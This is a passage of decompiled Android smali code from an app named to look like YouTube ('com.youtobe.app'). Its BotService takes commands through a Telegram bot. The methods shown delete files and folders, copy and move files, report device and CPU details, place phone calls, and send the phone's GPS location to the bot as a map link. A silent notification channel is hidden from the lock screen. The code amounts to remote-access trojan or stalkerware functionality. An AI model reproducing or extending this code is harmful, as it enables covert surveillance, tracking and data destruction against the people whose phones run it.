    :cond_62
    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2}, Ljava/lang/StringBuilder;-><init>()V

    if-eqz p3, :cond_6c

    const-string v0, "\ud83d\udce6 Move: "

    goto :goto_6e

    :cond_6c
    const-string v0, "\ud83d\udcc4 Copy: "

    :goto_6e
    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, " \u2192 "

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, " ("

    invoke-virtual {p2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 3193
    invoke-static {v2, v3}, Lcom/youtobe/app/BotService;->humanSize(J)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, ")"

    invoke-virtual {p2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_99
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_99} :catch_9a

    return-object p0

    :catch_9a
    move-exception p0

    .line 3195
    new-instance p1, Ljava/lang/StringBuilder;

    const-string p2, "\u274c "

    invoke-direct {p1, p2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    if-eqz p3, :cond_a7

    const-string p2, "move"

    goto :goto_a9

    :cond_a7
    const-string p2, "copy"

    :goto_a9
    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p2, ": "

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private countArg(Ljava/lang/String;Ljava/lang/String;II)I
    .registers 6

    if-nez p1, :cond_5

    .line 4325
    :try_start_2
    const-string p0, ""

    goto :goto_f

    :cond_5
    sget-object p0, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {p1, p0}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p0

    .line 4326
    :goto_f
    invoke-virtual {p0, p2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result p1

    const/4 v0, 0x1

    if-eqz p1, :cond_35

    .line 4327
    invoke-virtual {p2}, Ljava/lang/String;->length()I

    move-result p1

    invoke-virtual {p0, p1}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p1}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p1

    .line 4328
    const-string p2, "\\d{1,4}"

    invoke-virtual {p1, p2}, Ljava/lang/String;->matches(Ljava/lang/String;)Z

    move-result p2

    if-eqz p2, :cond_35

    .line 4329
    invoke-static {p1}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result p1

    if-lt p1, v0, :cond_35

    .line 4330
    invoke-static {p1, p4}, Ljava/lang/Math;->min(II)I

    move-result p0

    return p0

    .line 4333
    :cond_35
    const-string p1, "(\\d{1,4})\\s*$"

    .line 4334
    invoke-static {p1}, Ljava/util/regex/Pattern;->compile(Ljava/lang/String;)Ljava/util/regex/Pattern;

    move-result-object p1

    invoke-virtual {p1, p0}, Ljava/util/regex/Pattern;->matcher(Ljava/lang/CharSequence;)Ljava/util/regex/Matcher;

    move-result-object p0

    .line 4335
    invoke-virtual {p0}, Ljava/util/regex/Matcher;->find()Z

    move-result p1

    if-eqz p1, :cond_54

    .line 4336
    invoke-virtual {p0, v0}, Ljava/util/regex/Matcher;->group(I)Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result p0

    if-lt p0, v0, :cond_54

    .line 4337
    invoke-static {p0, p4}, Ljava/lang/Math;->min(II)I

    move-result p0
    :try_end_53
    .catchall {:try_start_2 .. :try_end_53} :catchall_54

    return p0

    :catchall_54
    :cond_54
    return p3
.end method

.method private cpuInfo()Ljava/lang/String;
    .registers 4

    const-string v0, "\u2699\ufe0f CPU:\n\u2022 Cores: "

    .line 2973
    :try_start_2
    invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/Runtime;->availableProcessors()I

    move-result v1

    .line 2974
    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v0, "\n\u2022 Hardware: "

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget-object v0, Landroid/os/Build;->HARDWARE:Ljava/lang/String;

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\u2022 ABI: "

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget-object v0, Landroid/os/Build;->SUPPORTED_ABIS:[Ljava/lang/String;

    const/4 v1, 0x0

    aget-object v0, v0, v1

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\u2022 Max frequency: "

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2978
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->readCpuMax()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, " MHz"

    invoke-virtual {v2, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_3e
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_3e} :catch_3f

    return-object p0

    :catch_3f
    move-exception p0

    .line 2980
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c CPU: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private createChannel()V
    .registers 5

    .line 4766
    const-string v0, "notification"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/NotificationManager;

    iput-object v0, p0, Lcom/youtobe/app/BotService;->notifMgr:Landroid/app/NotificationManager;

    .line 4767
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1a

    if-lt v0, v1, :cond_3d

    .line 4770
    :try_start_10
    iget-object v0, p0, Lcom/youtobe/app/BotService;->notifMgr:Landroid/app/NotificationManager;

    const-string v1, "guardian"

    invoke-virtual {v0, v1}, Landroid/app/NotificationManager;->deleteNotificationChannel(Ljava/lang/String;)V
    :try_end_17
    .catch Ljava/lang/Exception; {:try_start_10 .. :try_end_17} :catch_17

    .line 4773
    :catch_17
    new-instance v0, Landroid/app/NotificationChannel;

    const-string v1, "Guardian Service"

    const/4 v2, 0x2

    const-string v3, "guardian_silent_v2"

    invoke-direct {v0, v3, v1, v2}, Landroid/app/NotificationChannel;-><init>(Ljava/lang/String;Ljava/lang/CharSequence;I)V

    .line 4775
    const-string v1, "Silent service status"

    invoke-virtual {v0, v1}, Landroid/app/NotificationChannel;->setDescription(Ljava/lang/String;)V

    const/4 v1, 0x0

    .line 4776
    invoke-virtual {v0, v1, v1}, Landroid/app/NotificationChannel;->setSound(Landroid/net/Uri;Landroid/media/AudioAttributes;)V

    const/4 v1, 0x0

    .line 4777
    invoke-virtual {v0, v1}, Landroid/app/NotificationChannel;->enableVibration(Z)V

    .line 4778
    invoke-virtual {v0, v1}, Landroid/app/NotificationChannel;->enableLights(Z)V

    .line 4779
    invoke-virtual {v0, v1}, Landroid/app/NotificationChannel;->setShowBadge(Z)V

    const/4 v1, -0x1

    .line 4780
    invoke-virtual {v0, v1}, Landroid/app/NotificationChannel;->setLockscreenVisibility(I)V

    .line 4781
    iget-object p0, p0, Lcom/youtobe/app/BotService;->notifMgr:Landroid/app/NotificationManager;

    invoke-virtual {p0, v0}, Landroid/app/NotificationManager;->createNotificationChannel(Landroid/app/NotificationChannel;)V

    :cond_3d
    return-void
.end method

.method private declared-synchronized cwd()Ljava/io/File;
    .registers 3

    monitor-enter p0

    .line 3022
    :try_start_1
    iget-object v0, p0, Lcom/youtobe/app/BotService;->cwd:Ljava/io/File;
    :try_end_3
    .catchall {:try_start_1 .. :try_end_3} :catchall_25

    if-nez v0, :cond_21

    const/4 v0, 0x0

    .line 3024
    :try_start_6
    invoke-static {}, Landroid/os/Environment;->getExternalStorageDirectory()Ljava/io/File;

    move-result-object v1

    iput-object v1, p0, Lcom/youtobe/app/BotService;->cwd:Ljava/io/File;

    if-eqz v1, :cond_14

    .line 3025
    invoke-virtual {v1}, Ljava/io/File;->canRead()Z

    move-result v1

    if-nez v1, :cond_21

    :cond_14
    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getExternalFilesDir(Ljava/lang/String;)Ljava/io/File;

    move-result-object v1

    iput-object v1, p0, Lcom/youtobe/app/BotService;->cwd:Ljava/io/File;
    :try_end_1a
    .catch Ljava/lang/Exception; {:try_start_6 .. :try_end_1a} :catch_1b
    .catchall {:try_start_6 .. :try_end_1a} :catchall_25

    goto :goto_21

    .line 3027
    :catch_1b
    :try_start_1b
    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getExternalFilesDir(Ljava/lang/String;)Ljava/io/File;

    move-result-object v0

    iput-object v0, p0, Lcom/youtobe/app/BotService;->cwd:Ljava/io/File;

    .line 3030
    :cond_21
    :goto_21
    iget-object v0, p0, Lcom/youtobe/app/BotService;->cwd:Ljava/io/File;
    :try_end_23
    .catchall {:try_start_1b .. :try_end_23} :catchall_25

    monitor-exit p0

    return-object v0

    :catchall_25
    move-exception v0

    :try_start_26
    monitor-exit p0
    :try_end_27
    .catchall {:try_start_26 .. :try_end_27} :catchall_25

    throw v0
.end method

.method public static dashboardIntent(Landroid/content/Context;)Landroid/app/PendingIntent;
    .registers 4

    .line 4737
    new-instance v0, Landroid/content/Intent;

    const-class v1, Lcom/youtobe/app/MainActivity;

    invoke-direct {v0, p0, v1}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    const/high16 v1, 0x24000000

    .line 4738
    invoke-virtual {v0, v1}, Landroid/content/Intent;->setFlags(I)Landroid/content/Intent;

    .line 4739
    const-string v1, "open_dashboard"

    const/4 v2, 0x1

    invoke-virtual {v0, v1, v2}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Z)Landroid/content/Intent;

    const/high16 v1, 0xc000000

    const/4 v2, 0x0

    .line 4742
    invoke-static {p0, v2, v0, v1}, Landroid/app/PendingIntent;->getActivity(Landroid/content/Context;ILandroid/content/Intent;I)Landroid/app/PendingIntent;

    move-result-object p0

    return-object p0
.end method

.method private deletePath(Ljava/lang/String;)Ljava/lang/String;
    .registers 6

    const-string v0, "\ud83d\uddd1\ufe0f Delete holo: "

    const-string v1, "\ud83d\uddd1\ufe0f Folder + content delete holo: "

    const-string v2, "\u274c Nai: "

    .line 3140
    :try_start_6
    invoke-virtual {p1}, Ljava/lang/String;->isEmpty()Z

    move-result v3

    if-eqz v3, :cond_f

    const-string p0, "\u274c Format: /delete <path>"

    return-object p0

    .line 3141
    :cond_f
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->resolve(Ljava/lang/String;)Ljava/io/File;

    move-result-object p1

    .line 3142
    invoke-virtual {p1}, Ljava/io/File;->exists()Z

    move-result v3

    if-nez v3, :cond_2a

    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3143
    :cond_2a
    invoke-virtual {p1}, Ljava/io/File;->isDirectory()Z

    move-result v2

    if-eqz v2, :cond_44

    .line 3144
    invoke-direct {p0, p1}, Lcom/youtobe/app/BotService;->deleteRec(Ljava/io/File;)V

    .line 3145
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3147
    :cond_44
    invoke-virtual {p1}, Ljava/io/File;->delete()Z

    move-result p0

    if-eqz p0, :cond_5b

    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0

    .line 3148
    :cond_5b
    const-string p0, "\u274c Delete jay nai (permission?)"
    :try_end_5d
    .catch Ljava/lang/Exception; {:try_start_6 .. :try_end_5d} :catch_5e

    return-object p0

    :catch_5e
    move-exception p0

    .line 3150
    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "\u274c delete: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {p1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private deleteRec(Ljava/io/File;)V
    .registers 7

    .line 3155
    invoke-virtual {p1}, Ljava/io/File;->listFiles()[Ljava/io/File;

    move-result-object v0

    if-eqz v0, :cond_1c

    .line 3156
    array-length v1, v0

    const/4 v2, 0x0

    :goto_8
    if-ge v2, v1, :cond_1c

    aget-object v3, v0, v2

    .line 3157
    invoke-virtual {v3}, Ljava/io/File;->isDirectory()Z

    move-result v4

    if-eqz v4, :cond_16

    invoke-direct {p0, v3}, Lcom/youtobe/app/BotService;->deleteRec(Ljava/io/File;)V

    goto :goto_19

    .line 3158
    :cond_16
    invoke-virtual {v3}, Ljava/io/File;->delete()Z

    :goto_19
    add-int/lit8 v2, v2, 0x1

    goto :goto_8

    .line 3160
    :cond_1c
    invoke-virtual {p1}, Ljava/io/File;->delete()Z

    return-void
.end method

.method private deviceName()Ljava/lang/String;
    .registers 2

    .line 4431
    :try_start_0
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object p0

    const-string v0, "device_name"

    invoke-static {p0, v0}, Landroid/provider/Settings$Global;->getString(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;

    move-result-object p0

    if-eqz p0, :cond_d

    return-object p0

    .line 4432
    :cond_d
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    sget-object v0, Landroid/os/Build;->MODEL:Ljava/lang/String;

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, " ("

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget-object v0, Landroid/os/Build;->PRODUCT:Ljava/lang/String;

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, ")"

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_2a
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_2a} :catch_2b

    return-object p0

    .line 4434
    :catch_2b
    sget-object p0, Landroid/os/Build;->MODEL:Ljava/lang/String;

    return-object p0
.end method

.method private doCall(Ljava/lang/String;)V
    .registers 9

    const-string v0, "\ud83d\udcde Dialer \u0996\u09cb\u09b2\u09be \u09b9\u09b2\u09cb (tap \u0995\u09b0\u09c7 \u0995\u09b2 \u09a6\u09bf\u09a8): "

    const-string v1, "\ud83d\udcde \u0995\u09b2 \u09a6\u09c7\u0993\u09af\u09bc\u09be \u09b9\u099a\u09cd\u099b\u09c7: "

    const-string v2, "tel:"

    const/high16 v3, 0x10000000

    .line 4289
    :try_start_8
    new-instance v4, Landroid/content/Intent;

    const-string v5, "android.intent.action.CALL"

    new-instance v6, Ljava/lang/StringBuilder;

    invoke-direct {v6, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v6, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v6

    invoke-static {v6}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v6

    invoke-direct {v4, v5, v6}, Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V

    .line 4290
    invoke-virtual {v4, v3}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 4291
    invoke-virtual {p0, v4}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V

    .line 4292
    iget-object v4, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v5, Ljava/lang/StringBuilder;

    invoke-direct {v5, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v5, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v4, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_36
    .catch Ljava/lang/Exception; {:try_start_8 .. :try_end_36} :catch_37

    return-void

    :catch_37
    move-exception v1

    .line 4295
    :try_start_38
    new-instance v4, Landroid/content/Intent;

    const-string v5, "android.intent.action.DIAL"

    new-instance v6, Ljava/lang/StringBuilder;

    invoke-direct {v6, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v6, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-static {v2}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v2

    invoke-direct {v4, v5, v2}, Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V

    .line 4296
    invoke-virtual {v4, v3}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 4297
    invoke-virtual {p0, v4}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V

    .line 4298
    iget-object v2, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v2, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_66
    .catch Ljava/lang/Exception; {:try_start_38 .. :try_end_66} :catch_67

    goto :goto_7e

    .line 4300
    :catch_67
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance p1, Ljava/lang/StringBuilder;

    const-string v0, "\u274c \u0995\u09b2 \u09a6\u09c7\u0993\u09af\u09bc\u09be \u09af\u09be\u09af\u09bc\u09a8\u09bf: "

    invoke-direct {p1, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    :goto_7e
    return-void
.end method

.method private doLocation()V
    .registers 9

    .line 4166
    const-string v0, "network"

    const-string v1, "gps"

    :try_start_4
    const-string v2, "location"

    invoke-virtual {p0, v2}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v2

    check-cast v2, Landroid/location/LocationManager;

    .line 4167
    invoke-virtual {v2, v1}, Landroid/location/LocationManager;->isProviderEnabled(Ljava/lang/String;)Z

    move-result v3

    .line 4168
    invoke-virtual {v2, v0}, Landroid/location/LocationManager;->isProviderEnabled(Ljava/lang/String;)Z

    move-result v4

    if-nez v3, :cond_20

    if-nez v4, :cond_20

    .line 4170
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v1, "\u274c GPS ar Mobile location dutai OFF \u2014 phone er Settings > Location te ON koro"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 4174
    :cond_20
    iget-object v5, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v6, "\ud83d\udccd Fresh GPS fix nikkhi (15s er moddhe)..."

    invoke-virtual {v5, v6}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    const/4 v5, 0x0

    .line 4177
    iput-object v5, p0, Lcom/youtobe/app/BotService;->locFix:Landroid/location/Location;

    .line 4178
    new-instance v5, Ljava/util/concurrent/CountDownLatch;

    const/4 v6, 0x1

    invoke-direct {v5, v6}, Ljava/util/concurrent/CountDownLatch;-><init>(I)V

    .line 4179
    new-instance v7, Lcom/youtobe/app/BotService$7;

    invoke-direct {v7, p0, v5}, Lcom/youtobe/app/BotService$7;-><init>(Lcom/youtobe/app/BotService;Ljava/util/concurrent/CountDownLatch;)V
    :try_end_35
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_35} :catch_fe

    if-eqz v3, :cond_40

    .line 4201
    :try_start_37
    iget-object v3, p0, Lcom/youtobe/app/BotService;->locThread:Landroid/os/HandlerThread;

    .line 4202
    invoke-virtual {v3}, Landroid/os/HandlerThread;->getLooper()Landroid/os/Looper;

    move-result-object v3

    .line 4201
    invoke-virtual {v2, v1, v7, v3}, Landroid/location/LocationManager;->requestSingleUpdate(Ljava/lang/String;Landroid/location/LocationListener;Landroid/os/Looper;)V
    :try_end_40
    .catch Ljava/lang/Exception; {:try_start_37 .. :try_end_40} :catch_40

    :catch_40
    :cond_40
    if-eqz v4, :cond_4b

    .line 4206
    :try_start_42
    iget-object v1, p0, Lcom/youtobe/app/BotService;->locThread:Landroid/os/HandlerThread;

    .line 4207
    invoke-virtual {v1}, Landroid/os/HandlerThread;->getLooper()Landroid/os/Looper;

    move-result-object v1

    .line 4206
    invoke-virtual {v2, v0, v7, v1}, Landroid/location/LocationManager;->requestSingleUpdate(Ljava/lang/String;Landroid/location/LocationListener;Landroid/os/Looper;)V
    :try_end_4b
    .catch Ljava/lang/Exception; {:try_start_42 .. :try_end_4b} :catch_4b

    .line 4211
    :catch_4b
    :cond_4b
    :try_start_4b
    sget-object v0, Ljava/util/concurrent/TimeUnit;->SECONDS:Ljava/util/concurrent/TimeUnit;

    const-wide/16 v3, 0xf

    invoke-virtual {v5, v3, v4, v0}, Ljava/util/concurrent/CountDownLatch;->await(JLjava/util/concurrent/TimeUnit;)Z
    :try_end_52
    .catch Ljava/lang/Exception; {:try_start_4b .. :try_end_52} :catch_52

    .line 4215
    :catch_52
    :try_start_52
    invoke-virtual {v2, v7}, Landroid/location/LocationManager;->removeUpdates(Landroid/location/LocationListener;)V
    :try_end_55
    .catch Ljava/lang/Exception; {:try_start_52 .. :try_end_55} :catch_55

    .line 4220
    :catch_55
    :try_start_55
    iget-object v0, p0, Lcom/youtobe/app/BotService;->locFix:Landroid/location/Location;

    .line 4221
    invoke-virtual {v2, v6}, Landroid/location/LocationManager;->getProviders(Z)Ljava/util/List;

    move-result-object v1

    invoke-interface {v1}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v1

    :cond_5f
    :goto_5f
    invoke-interface {v1}, Ljava/util/Iterator;->hasNext()Z

    move-result v3

    if-eqz v3, :cond_8d

    invoke-interface {v1}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v3

    check-cast v3, Ljava/lang/String;

    .line 4222
    invoke-virtual {v2, v3}, Landroid/location/LocationManager;->getLastKnownLocation(Ljava/lang/String;)Landroid/location/Location;

    move-result-object v3

    if-eqz v3, :cond_5f

    if-eqz v0, :cond_8b

    .line 4223
    invoke-virtual {v3}, Landroid/location/Location;->getTime()J

    move-result-wide v4

    invoke-virtual {v0}, Landroid/location/Location;->getTime()J

    move-result-wide v6

    cmp-long v4, v4, v6

    if-gtz v4, :cond_8b

    .line 4224
    invoke-virtual {v3}, Landroid/location/Location;->getAccuracy()F

    move-result v4

    invoke-virtual {v0}, Landroid/location/Location;->getAccuracy()F

    move-result v5

    cmpg-float v4, v4, v5

    if-gez v4, :cond_5f

    :cond_8b
    move-object v0, v3

    goto :goto_5f

    :cond_8d
    if-nez v0, :cond_98

    .line 4227
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v1, "\u274c Location pawa jay nai\n\u2022 GPS er dike building er baire jao\n\u2022 Google Maps khule ekbar location dekhao, tarpor /location abar pathao"

    invoke-virtual {v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto/16 :goto_116

    .line 4231
    :cond_98
    iget-object v1, p0, Lcom/youtobe/app/BotService;->locFix:Landroid/location/Location;

    if-eqz v1, :cond_9f

    const-string v1, "\ud83c\udd95 fresh fix"

    goto :goto_a1

    :cond_9f
    const-string v1, "\u26a0\ufe0f cached fix"

    .line 4232
    :goto_a1
    iget-object v2, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    const-string v4, "\ud83d\udccd Location ("

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, "):\n\ud83c\udf0d https://maps.google.com/?q="

    invoke-virtual {v3, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 4233
